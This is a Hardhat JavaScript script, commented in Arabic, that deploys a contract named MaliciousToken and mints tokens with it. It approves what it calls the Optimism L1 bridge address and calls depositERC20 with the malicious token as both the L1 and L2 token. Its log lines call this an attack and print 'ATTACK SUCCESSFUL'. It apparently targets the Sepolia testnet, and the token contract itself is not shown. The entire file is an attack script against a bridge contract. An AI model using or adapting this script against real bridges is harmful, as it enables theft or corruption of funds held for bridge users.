const { ethers } = require("hardhat");

async function main() {
  // --- 1. الإعدادات والطباعة الأولية ---
  const [deployer] = await ethers.getSigners();
  console.log("Deployer Address:", deployer.address);

  const balance = await ethers.provider.getBalance(deployer.address);
  console.log("Initial Balance:", ethers.formatEther(balance), "ETH");
  console.log("----------------------------------------------------");

  // --- 2. عنوان جسر Optimism L1 ---
  const L1_BRIDGE_ADDRESS_RAW = "0xfb92651325105558934451b499157fe239b13d61";
  // **هذا هو السطر الجديد الذي يحل المشكلة نهائيًا**
  const L1_BRIDGE_ADDRESS = ethers.getAddress(L1_BRIDGE_ADDRESS_RAW);

  // --- 3. نشر العقد الخبيث ---
  console.log("Deploying MaliciousToken...");
  const MaliciousTokenFactory = await ethers.getContractFactory("MaliciousToken");
  const maliciousToken = await MaliciousTokenFactory.deploy([L1_BRIDGE_ADDRESS]);
  await maliciousToken.waitForDeployment();
  console.log("MaliciousToken deployed to:", await maliciousToken.getAddress());
  console.log("----------------------------------------------------");

  // --- 4. سك العملات الخبيثة ---
  console.log("Minting 100 MAL to deployer...");
  const mintTx = await maliciousToken.mint(deployer.address, ethers.parseUnits("100", 18));
  await mintTx.wait();
  const malBalance = await maliciousToken.balanceOf(deployer.address);
  console.log("Deployer's MAL balance:", ethers.formatUnits(malBalance, 18));
  console.log("----------------------------------------------------");

  // --- 5. الموافقة على الجسر لإنفاق العملات ---
  console.log(`Approving L1 Bridge (${L1_BRIDGE_ADDRESS}) to spend tokens...`);
  const approveTx = await maliciousToken.approve(L1_BRIDGE_ADDRESS, ethers.parseUnits("100", 18));
  await approveTx.wait();
  console.log("Approval successful.");
  console.log("----------------------------------------------------");

  // --- 6. تنفيذ الهجوم ---
  console.log("Executing attack by calling depositERC20...");
  const l1Bridge = await ethers.getContractAt("IL1StandardBridge", L1_BRIDGE_ADDRESS);

  const attackTx = await l1Bridge.depositERC20(
    await maliciousToken.getAddress(), // l1Token
    await maliciousToken.getAddress(), // l2Token
    deployer.address,                  // to
    ethers.parseUnits("100", 18),      // amount
    200000,                            // l2Gas
    "0x"                               // data
  );

  console.log("Attack transaction sent! Waiting for confirmation...");
  const receipt = await attackTx.wait();
  console.log("----------------------------------------------------");
  console.log("ATTACK SUCCESSFUL!");
  console.log("Transaction Hash:", receipt.hash);
  console.log("Review the transaction on Sepolia Etherscan to confirm the state change.");
  console.log("----------------------------------------------------");

  const finalBalance = await ethers.provider.getBalance(deployer.address);
  console.log("Final Balance:", ethers.formatEther(finalBalance), "ETH");
}

main()
  .then(() => process.exit(0))
  .catch((error) => {
    console.error("ATTACK FAILED");
    console.error(error);
    process.exit(1);
  });
